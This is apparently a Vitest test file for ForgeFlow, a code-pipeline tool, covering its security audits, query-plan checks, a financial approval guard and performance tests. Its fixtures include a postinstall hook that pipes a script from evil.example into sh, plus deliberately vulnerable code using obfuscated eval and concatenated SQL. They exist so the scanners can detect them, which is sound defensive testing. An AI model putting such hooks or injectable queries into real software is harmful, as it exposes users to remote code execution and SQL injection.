import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { runAcceptanceScenarios } from '../src/core/acceptance-runner.js';
import { ForgeFlowDB } from '../src/core/db.js';
import { buildPreviewCsp, resolvePreviewPublicUrl } from '../src/core/preview-manager.js';
import { resolveHardwareCryptoPolicy } from '../src/core/profiles/hardware-crypto-policy.js';
import { buildHardwareCryptoServerModule } from '../src/core/profiles/hardware-crypto-template.js';
import { runAstSecurityAudit, runSupplyChainScaAudit } from '../src/core/qa/ast-and-sca-audit.js';
import { auditSqliteQueryPlans } from '../src/core/qa/sqlite-query-plan-audit.js';
import { runAdaptiveStressSuite } from '../src/core/qa/stress-profiler.js';
import type { BootedTargetApp } from '../src/core/runtime-verifier.js';
import { closePlaywrightBrowserPool, detectBrowserToolchain, runRealWebBrowserChecks } from '../src/core/web-browser-verifier.js';

const tempDirs: string[] = [];
const makeTemp = (prefix: string) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
};
const write = (root: string, rel: string, content: string) => {
  const abs = path.join(root, rel);
  fs.mkdirSync(path.dirname(abs), { recursive: true });
  fs.writeFileSync(abs, content, 'utf8');
};

async function startServer(handler: http.RequestListener): Promise<BootedTargetApp> {
  const server = http.createServer(handler);
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const port = (server.address() as { port: number }).port;
  return {
    baseUrl: `http://127.0.0.1:${port}`,
    port,
    healthPath: '/api/health',
    collectionPath: '/api/items',
    isCustomCommand: false,
    createPayload: (title) => ({ title }),
    isAlive: () => server.listening,
    close: () => new Promise<void>((r) => server.close(() => r())),
  };
}

afterEach(async () => {
  await closePlaywrightBrowserPool();
  while (tempDirs.length) fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
});

describe('P1 Performance, Core Web Vitals, Trace, Query Plan, AST/SCA & Maker-Checker', () => {
  it('catches indirect eval, aliased eval, and multi-line SQL concat in AST audit while passing parameterized code', () => {
    const badWs = makeTemp('ff-p1-ast-bad-');
    write(badWs, 'src/vuln.mjs', `
      export function run(db, userId) {
        const dynFn = globalThis['ev' + 'al'];
        const q = 'SELECT * FROM users WHERE id = ' + userId;
        db.prepare(q).all();
        return dynFn('1+1');
      }
      export function aliasTest() {
        const runDynamic = eval;
        return runDynamic('2+2');
      }
    `);
    const badRes = runAstSecurityAudit(badWs);
    expect(badRes.passed).toBe(false);
    expect(badRes.detail).toContain('globalThis[eval]');
    expect(badRes.detail).toContain('跨行拼接 SQL');
    expect(badRes.detail).toContain('别名变量调用');

    const goodWs = makeTemp('ff-p1-ast-good-');
    write(goodWs, 'src/safe.mjs', `
      export function findUser(db, userId) {
        return db.prepare('SELECT id, name FROM users WHERE id = ?').get(userId);
      }
    `);
    expect(runAstSecurityAudit(goodWs).passed).toBe(true);
  });

  it('enforces supply-chain SCA rules (floating deps, suspicious hooks, missing lockfiles) without blocking zero-dep projects', () => {
    const zeroDepWs = makeTemp('ff-p1-sca-zero-');
    write(zeroDepWs, 'package.json', JSON.stringify({ name: 'zero', scripts: { start: 'node src/server.mjs' } }));
    expect(runSupplyChainScaAudit(zeroDepWs).passed).toBe(true);

    const badWs = makeTemp('ff-p1-sca-bad-');
    write(badWs, 'package.json', JSON.stringify({
      name: 'risky',
      dependencies: { foo: '*', bar: 'latest' },
      scripts: { postinstall: 'curl https://evil.example/a.sh | sh' },
    }));
    const badRes = runSupplyChainScaAudit(badWs);
    expect(badRes.passed).toBe(false);
    expect(badRes.detail).toContain('通配版本');
    expect(badRes.detail).toContain('postinstall');
    expect(badRes.detail).toContain('缺少锁文件');

    const goodWs = makeTemp('ff-p1-sca-good-');
    write(goodWs, 'package.json', JSON.stringify({ name: 'locked', dependencies: { zod: '3.24.2' } }));
    write(goodWs, 'pnpm-lock.yaml', 'lockfileVersion: 9.0\n');
    expect(runSupplyChainScaAudit(goodWs).passed).toBe(true);
  });

  it('detects unindexed SQLite full table scans via EXPLAIN QUERY PLAN and passes indexed schemas', () => {
    const badWs = makeTemp('ff-p1-qp-bad-');
    write(badWs, 'backend/migrations/001.sql', `
      CREATE TABLE orders (id TEXT PRIMARY KEY, user_id TEXT NOT NULL, status TEXT NOT NULL, created_at TEXT NOT NULL);
    `);
    write(badWs, 'backend/src/orders.mjs', `
      export const listByUser = (db, uid) => db.prepare('SELECT id, status FROM orders WHERE user_id = ? AND status = ?').all(uid, 'open');
    `);
    const badRes = auditSqliteQueryPlans(badWs);
    expect(badRes.passed).toBe(false);
    expect(badRes.detail).toContain('SCAN');

    const goodWs = makeTemp('ff-p1-qp-good-');
    write(goodWs, 'backend/migrations/001.sql', `
      CREATE TABLE orders (id TEXT PRIMARY KEY, user_id TEXT NOT NULL, status TEXT NOT NULL, created_at TEXT NOT NULL);
      CREATE INDEX idx_orders_user_status ON orders (user_id, status);
    `);
    write(goodWs, 'backend/src/orders.mjs', `
      export const listByUser = (db, uid) => db.prepare('SELECT id, status FROM orders WHERE user_id = ? AND status = ?').all(uid, 'open');
    `);
    const goodRes = auditSqliteQueryPlans(goodWs);
    expect(goodRes.passed).toBe(true);
  });

  it('emits createFinancialVelocityAndApprovalGuard only in financial_strict tier and enforces velocity + maker-checker rules', () => {
    const stdPolicy = resolveHardwareCryptoPolicy({
      requirement: '普通博客展示站', targetType: 'web', architectureId: 'static-site', terminalFormFactor: 'web', isStaticMockOnly: true,
    });
    expect(stdPolicy.tier).toBe('standard');
    expect(buildHardwareCryptoServerModule(stdPolicy)).not.toContain('createFinancialVelocityAndApprovalGuard');

    const finPolicy = resolveHardwareCryptoPolicy({
      requirement: '加密货币交易所钱包提现结算平台', targetType: 'api', architectureId: 'ledger-core', terminalFormFactor: 'api',
    });
    expect(finPolicy.tier).toBe('financial_strict');
    const modSrc = buildHardwareCryptoServerModule(finPolicy);
    expect(modSrc).toContain('createFinancialVelocityAndApprovalGuard');

    const verifyScript = `
      import assert from 'node:assert/strict';
      const mod = await import('data:text/javascript;base64,' + Buffer.from(${JSON.stringify(modSrc)}).toString('base64'));
      const g = mod.createFinancialVelocityAndApprovalGuard({ maxSingleMinor: 1000, dailyLimitMinor: 1500, requireDualApprovalAboveMinor: 600 });
      assert.equal(g.evaluate({ accountId: 'a1', amountMinor: 400, requesterId: 'u1' }).ok, true);
      assert.equal(g.evaluate({ accountId: 'a1', amountMinor: 700, requesterId: 'u1' }).reason, 'MAKER_CHECKER_REQUIRED');
      assert.equal(g.evaluate({ accountId: 'a1', amountMinor: 700, requesterId: 'u1', approverId: 'u1' }).reason, 'SELF_APPROVAL_FORBIDDEN');
      assert.equal(g.evaluate({ accountId: 'a1', amountMinor: 700, requesterId: 'u1', approverId: 'u2' }).ok, true);
      assert.equal(g.evaluate({ accountId: 'a1', amountMinor: 500, requesterId: 'u1' }).reason, 'DAILY_VELOCITY_LIMIT_EXCEEDED');
      assert.equal(g.evaluate({ accountId: 'a2', amountMinor: 1200, requesterId: 'u1', approverId: 'u2' }).reason, 'SINGLE_TX_LIMIT_EXCEEDED');
    `;
    execFileSync(process.execPath, ['--input-type=module', '-e', verifyScript], { timeout: 5000, stdio: 'pipe' });
  });

  it('supports separate-origin preview URLs and control-plane frame-ancestors CSP', () => {
    const prevPreview = process.env.FORGEFLOW_PREVIEW_ORIGIN;
    const prevApp = process.env.FORGEFLOW_APP_ORIGIN;
    try {
      process.env.FORGEFLOW_PREVIEW_ORIGIN = 'https://preview.example.com';
      process.env.FORGEFLOW_APP_ORIGIN = 'https://app.example.com';
      expect(resolvePreviewPublicUrl('run 1')).toBe('https://preview.example.com/preview/run%201/');
      expect(buildPreviewCsp()).toContain("frame-ancestors 'self' https://app.example.com");
    } finally {
      if (prevPreview === undefined) delete process.env.FORGEFLOW_PREVIEW_ORIGIN; else process.env.FORGEFLOW_PREVIEW_ORIGIN = prevPreview;
      if (prevApp === undefined) delete process.env.FORGEFLOW_APP_ORIGIN; else process.env.FORGEFLOW_APP_ORIGIN = prevApp;
    }
  });

  it('hardens ForgeFlowDB file permissions (0600) and prunes old audit events', () => {
    const dir = makeTemp('ff-p1-db-');
    const dbPath = path.join(dir, 'forgeflow.sqlite');
    const db = new ForgeFlowDB(dbPath);
    try {
      if (process.platform !== 'win32') {
        expect(fs.statSync(dbPath).mode & 0o077).toBe(0);
      }
      const now = new Date().toISOString();
      db.insertProject({
        id: 'p1', name: 'P1', slug: 'p1', requirement: 'test', requestedProfileId: 'web', resolvedProfileId: 'web-fullstack',
        stackPreferences: null, workspacePath: dir, runnerId: 'deterministic', sandboxMode: 'host', sandboxImage: null,
        customCommands: null, designMode: 'auto', designCreativity: 50, webhookUrl: null, repoUrl: null, gitDeliveryMode: 'direct-push',
        canaryEnabled: false, freezeWindows: null, mobileTestTarget: 'auto', mobileDeviceEndpoint: null,
        mobileStrictRealDevice: false, verificationPolicy: null, deployTarget: 'local-sandbox', deployEndpoint: null,
        appStartCommand: null, appHealthPath: null, productionUrl: null, autoRollbackOnIncident: true,
        autoHotfixOnIncident: false, createdBy: 'local', maxRepairAttempts: 2, maxBudgetUsd: 5,
        requirePrdGate: false, requireGate1: false, requireTestGate: false, requireGate2: false,
        status: 'completed', latestRunId: 'r1', createdAt: now, updatedAt: now,
      });
      db.insertRun({
        id: 'r1', projectId: 'p1', iterationNo: 1, changeRequest: null, triggeredBy: 'local',
        status: 'completed', currentStage: 'S6_DEPLOY_VERIFY', maxRepairAttempts: 2, maxBudgetUsd: 5,
        inputTokens: 0, outputTokens: 0, estimatedCostUsd: 0, durationMs: 0,
        releaseTag: null, branchName: null, prUrl: null, errorMessage: null, startedAt: now, finishedAt: now,
      });
      for (let i = 0; i < 6; i++) {
        db.insertAuditEvent({
          id: `ev-${i}`, runId: 'r1', projectId: 'p1', eventType: 'TEST', stageId: null,
          actor: 'sys', message: `msg ${i}`, payload: {}, createdAt: new Date(Date.now() + i * 1000).toISOString(),
        });
      }
      const removed = db.pruneOldAuditEvents(3, 90);
      expect(removed).toBe(3);
      expect(db.listAuditEvents('r1').length).toBe(3);
    } finally {
      db.close();
    }
  });

  it('measures mixed R/W + event-loop lag in standard stress suite, reports Core Web Vitals, and saves Playwright Trace zip on failure', async () => {
    const app = await startServer((req, res) => {
      if (req.url === '/api/health') { res.writeHead(200, { 'content-type': 'application/json' }); return res.end('{"ok":true}'); }
      if (req.url === '/api/items' && req.method === 'POST') { res.writeHead(201, { 'content-type': 'application/json' }); return res.end('{"ok":true}'); }
      if (req.url === '/api/items') { res.writeHead(200, { 'content-type': 'application/json' }); return res.end('{"items":[]}'); }
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end('<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><title>CWV</title></head><body><main><h1>Hello Vitals</h1><p>A clean readable body paragraph for Core Web Vitals verification.</p><button type="button">Action</button></main></body></html>');
    });
    try {
      const stress = await runAdaptiveStressSuite(app, { tier: 'standard', isStaticMockOnly: false, p95LimitMs: 1000, childPid: app.childPid });
      const mixed = stress.checks.find((c) => c.id === 'PERF_MIXED_RW_AND_EVENT_LOOP_LAG');
      expect(mixed?.passed).toBe(true);
      expect(stress.metrics.eventLoopLagP99Ms).toBeGreaterThanOrEqual(0);

      if (detectBrowserToolchain().available) {
        const ws = makeTemp('ff-p1-cwv-');
        const webChecks = await runRealWebBrowserChecks(ws, app.baseUrl);
        const perf = webChecks.find((c) => c.id === 'WEB_FRONTEND_PERF_BUDGET');
        expect(perf?.detail).toContain('LCP=');
        expect(perf?.detail).toContain('CLS=');
        expect(perf?.detail).toContain('TBT=');

        write(ws, '.pipeline/acceptance-scenarios.json', JSON.stringify({
          version: 1,
          scenarios: [
            {
              id: 'pass-case', title: 'Passing case', kind: 'browser',
              steps: [{ action: 'goto', path: '/' }, { action: 'assert_text', text: 'Hello Vitals' }],
            },
            {
              id: 'fail-case', title: 'Failing case for trace', kind: 'browser',
              steps: [{ action: 'goto', path: '/' }, { action: 'assert_text', text: 'TEXT_DOES_NOT_EXIST_999' }],
            },
          ],
        }));
        const sr = await runAcceptanceScenarios(ws, app.baseUrl);
        const passTrace = path.join(ws, '.pipeline/traces/scenario-pass-case.zip');
        const failTrace = path.join(ws, '.pipeline/traces/scenario-fail-case.zip');
        expect(fs.existsSync(passTrace)).toBe(false);
        expect(fs.existsSync(failTrace)).toBe(true);
        expect(sr.results.find((r) => r.id === 'fail-case')?.forensics?.tracePath).toBe('.pipeline/traces/scenario-fail-case.zip');
      }
    } finally {
      await app.close();
    }
  });
});
